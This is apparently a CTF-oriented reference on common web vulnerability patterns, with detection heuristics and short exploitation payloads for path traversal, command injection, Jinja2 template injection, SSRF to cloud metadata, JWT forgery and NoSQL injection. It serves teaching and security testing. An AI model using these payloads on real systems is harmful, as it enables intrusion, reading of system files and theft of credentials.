# Web Vulnerability Patterns Reference

This reference catalogs the most common vulnerability patterns in web CTF challenges, with detection heuristics and exploitation guidance.

## 1. Type Juggling & Type Confusion

### JavaScript Specific

**Unary plus coercion (`+value`)**
The `+` unary operator converts values to numbers:
```
+0         → 0
+1         → 1
+"10"      → 10
+"0"       → 0
+""        → 0
+true      → 1
+false     → 0
+null      → 0
+undefined → NaN
+"abc"     → NaN
+[]        → 0
+[1]       → 1
+[1,2]     → NaN
```

**Negated coercion (`!+value`)**
Often used as an `isSample` or `isFree` check:
```
!+0         → true   (0 is falsy)
!+1         → false
!+"10"      → false
!+"0"       → true   (+"0" = 0, !0 = true)
!+""        → true
!+true      → false  (+true = 1, !1 = false)
!+false     → true   (+false = 0, !0 = true)
!+null      → true
!+undefined → true   (+undefined = NaN, !NaN = true)
!+"abc"     → true   (+"abc" = NaN, !NaN = true)
```

**String + Number concatenation**
This is one of the most exploitable JS behaviors:
```js
0 + "10"     → "010"      (string!)
"010" + 20   → "01020"    (string!)
"01020" + 40 → "0102040"  (string!)
```
Compare with:
```js
0 + 10       → 10         (number)
10 + 20      → 30         (number)
```

**Detection heuristic:** Look for `.reduce((l, r) => l + r, 0)` where the values being summed might include strings. Check the data source — are prices stored as strings in JSON/DB?

**Exploitation:** If the first item added to the sum has a string price, the entire chain becomes string concatenation. The resulting "sum" is a string like "01020", and when compared with `>` to a number, JS converts the string to a number: `Number("01020") = 1020`. This can make the total appear lower than it actually is.

### PHP Specific

**Loose comparison (`==`)**
```php
"0" == false  // true
"0" == null   // false
"" == false   // true
"" == null    // true
"0e1234" == 0 // true (scientific notation)
"1" == true   // true
```

**Type juggling in `strcmp`**
```php
strcmp([], "password") // Warning + returns 0 (null) which == 0
```

## 2. Business Logic Flaws

### Price Manipulation
**Pattern:** The cart/order system checks affordability using one method but deducts using another.

**What to look for:**
- Is the price check using the same data type and calculation as the deduction?
- Can you control properties of cart items (is_sample, quantity, discount) that affect the price calculation?
- Are "free" items (samples, trials) checked differently at purchase vs at add-to-cart?

**The sample/full version trick:**
If adding an item as "sample" bypasses the price check, but checkout gives you the full version, the check is:
```
Add phase:    is it a sample? → yes → skip price check
Checkout:     is it a sample? → ??? → which file to serve?
```
If these two checks use different truthiness evaluations, you get the full file for free.

### Race Conditions (TOCTOU)
**Pattern:** Check balance → (window) → deduct balance. If you can add to cart in the window, you spend more than you have.

**Detection:** Look for non-atomic check-then-act patterns:
```js
const balance = await getBalance(user);      // CHECK
if (cost > balance) return "too poor";        // CHECK
// ... time passes ...
await deductBalance(user, cost);              // ACT
```

**Exploitation:** Send many concurrent requests. Some will pass the check before any deduction happens.

### Integer Overflow / Underflow
**Pattern:** Negative quantities, negative prices, or very large numbers that overflow.
```
quantity: -1, price: 100 → total: -100 → balance increases!
```

## 3. Path Traversal

**Pattern:** User input is concatenated into a file path:
```js
const file = 'uploads/' + req.params.filename;
```

**Exploitation:**
```
filename=../../../etc/passwd
filename=....//....//etc/passwd  (bypass ../ filter)
filename=%2e%2e%2f%2e%2e%2fetc/passwd  (URL encoded)
filename=..%00.txt  (null byte before extension check)
```

**Detection heuristic:** Look for string concatenation or template literals building file paths from user input.

## 4. SQL Injection

**Pattern:** User input interpolated directly into SQL:
```js
// VULNERABLE
db.query(`SELECT * FROM users WHERE id = ${req.params.id}`);

// SAFE (parameterized)
db.query('SELECT * FROM users WHERE id = ?', [req.params.id]);

// SAFE (tagged template in Bun/Postgres)
db`SELECT * FROM users WHERE id = ${req.params.id}`;
```

**Note:** Tagged template literals (like Bun's `SQL` or `postgres`) are typically safe — they handle parameterization internally. Don't flag these as injection.

## 5. Prototype Pollution (JavaScript)

**Pattern:** User-controlled object merged into application state:
```js
Object.assign(config, req.body);  // can set __proto__
const obj = { ...defaults, ...req.body };  // safer but still check
```

**Exploitation:**
```json
{"__proto__": {"isAdmin": true}}
```

## 6. Server-Side Request Forgery (SSRF)

**Pattern:** Server fetches a URL from user input:
```js
const response = await fetch(req.body.url);
```

**Exploitation:**
```
url=http://localhost:6379/  (access internal Redis)
url=http://169.254.169.254/latest/meta-data/  (AWS metadata)
url=file:///etc/passwd  (local files)
```

## 7. Deserialization

**Pattern:** Application parses user input and trusts the structure:
```js
const data = JSON.parse(req.body.data);
doSomethingWith(data.items);  // what if items has extra fields?
```

**Combined with prototype pollution:** If parsed JSON is spread into objects.

## 8. Command Injection

**Pattern:** User input in system commands:
```js
exec(`convert ${req.file.path} output.png`);  // VULNERABLE
```

**Exploitation:**
```
filename=;cat /flag.txt
filename=$(cat /flag.txt)
filename=`cat /flag.txt`
```

## 9. Template Injection (SSTI)

**Pattern:** User input rendered in a template engine:
```python
render_template_string(user_input)  # Jinja2 SSTI
```

**Exploitation (Jinja2):**
```
{{config}}
{{request.application.__globals__.__builtins__.__import__('os').popen('cat /flag').read()}}
```

## 10. JWT Vulnerabilities

**Algorithm confusion (`alg: none`):**
```json
// Header: {"alg": "none", "typ": "JWT"}
// Payload: {"sub": "admin", "role": "admin"}
// Signature: (empty)
```
Many JWT libraries accept `alg: none` if not explicitly blocked, allowing signature bypass.

**Key confusion (RS256 → HS256):**
If the server uses RS256 (asymmetric) but the JWT header says HS256 (symmetric), some libraries will use the public key as the HMAC secret. Since the public key is known, you can forge tokens.

**Detection:** Look for JWT handling code. Check if `alg` is validated against an allowlist. Check if the library version has known vulnerabilities.

## 11. NoSQL Injection (MongoDB)

**Operator injection:**
```json
// Normal: {"username": "admin", "password": "secret"}
// Attack: {"username": "admin", "password": {"$ne": ""}}
// This matches any non-empty password!

// Other operators:
{"$gt": ""}     // greater than empty string (matches everything)
{"$regex": ".*"} // regex match all
{"$where": "sleep(5000)"} // time-based blind injection
```

**Detection:** Look for `find()`, `findOne()`, `updateOne()` where user input is passed directly as the query object without sanitization.

## 12. Weak Randomness / Predictable Tokens

**Pattern:** Session tokens, CSRF tokens, or reset codes generated with weak PRNGs.
```js
Math.random()  // Not cryptographically secure
Date.now()     // Predictable
```

**Detection:** Look for `Math.random()`, `Date.now()`, simple counters, or non-crypto random sources used for security-sensitive values. Secure alternatives: `crypto.randomUUID()`, `crypto.getRandomValues()`, `secrets.token_hex()` (Python).

## 13. ReDoS (Regular Expression Denial of Service)

**Pattern:** Regex with nested quantifiers that cause catastrophic backtracking:
```js
/(a+)+b/.test("aaaaaaaaaaaaaaaaaaaaaaaaaac")  // Hangs!
/^(([a-z])+.)+[A-Z]([a-z])+$/.test(evil_input)  // Catastrophic
```

**Detection:** Look for user input being tested against regex with patterns like `(a+)+`, `(a*)*`, `(a|b|a)+`. Tools like `redos-checker` can identify vulnerable patterns.

**Exploitation:** Send input that maximizes backtracking to cause server timeout/DoS.

## Detection Strategy

When analyzing a CTF challenge, go through each pattern above and ask:

1. **Is user input involved?** Trace from `req.body`, `req.params`, `req.query`, `req.cookies` to where it's used.
2. **Is there a type mismatch?** Does the code assume a type that the user can violate?
3. **Is there a check-act gap?** Is there a window between validating something and acting on it?
4. **Is there a logic inconsistency?** Does the same data get interpreted differently in different code paths?
5. **Is there missing validation?** Are object properties trusted without checking?

The vulnerability in CTF challenges is always intentional. If something looks slightly off — a string where a number should be, a missing validation, a weird coercion — that's probably the bug.
